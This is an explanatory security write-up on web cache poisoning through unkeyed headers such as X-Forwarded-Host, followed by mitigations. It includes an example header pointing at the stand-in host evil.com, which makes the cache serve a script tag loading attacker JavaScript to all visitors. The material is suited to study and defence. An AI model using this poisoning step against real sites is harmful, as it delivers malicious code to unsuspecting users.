# Unkeyed Headers and Poisoning

This is the most direct method of executing a Web Cache Poisoning attack. It relies on finding a specific HTTP header that the cache ignores, but the backend reflects into the HTML.

**The Setup:**
The backend developer wants to dynamically generate a link to a Javascript file. They decide to use the `X-Forwarded-Host` header to determine the domain.
`<script src="https://[X-FORWARDED-HOST-VALUE]/script.js"></script>`

**The Exploit:**
1. The hacker sends a request for the homepage, appending a safe cache buster (`/?cb=123`) to isolate the test.
2. The hacker adds a malicious Unkeyed Header:
   `X-Forwarded-Host: evil.com`
3. The cache sees the request for `/?cb=123`. It ignores the `X-Forwarded-Host` header because it's unkeyed. It forwards the request to the backend.
4. The backend server reads the header and generates the poisoned HTML:
   `<script src="https://evil.com/script.js"></script>`
5. The backend sends it to the cache.
6. The cache saves this poisoned HTML under the key `/?cb=123`.

If the hacker removes the cache buster and executes this on the live homepage (`/`), the cache will save the poisoned HTML and serve it to every visitor, forcing their browsers to download the hacker's malicious JavaScript.

**Where to Look (Golden Points):**
*   **Param Miner:** Finding Unkeyed Headers manually is incredibly tedious. You must use an automated tool like the "Param Miner" extension in Burp Suite. It systematically injects thousands of obscure headers (`X-Host`, `X-Original-URL`, `Forwarded`) into requests to see if they alter the server's response.

<br>

# Prevention / Mitigation
*   **Disable Unkeyed Inputs:** The backend should ignore headers like `X-Forwarded-Host` unless they are explicitly required. If they are required, the CDN must be configured to include them in the Cache Key.
*   **Avoid Caching Dynamic Pages:** Only cache truly static assets (images, CSS). Avoid caching HTML pages that dynamically reflect headers or URL parameters.
*   **Audit CDN Configurations:** Regularly test the staging environment to ensure the CDN and the backend framework interpret URL delimiters (like semicolons vs ampersands) in the exact same way.
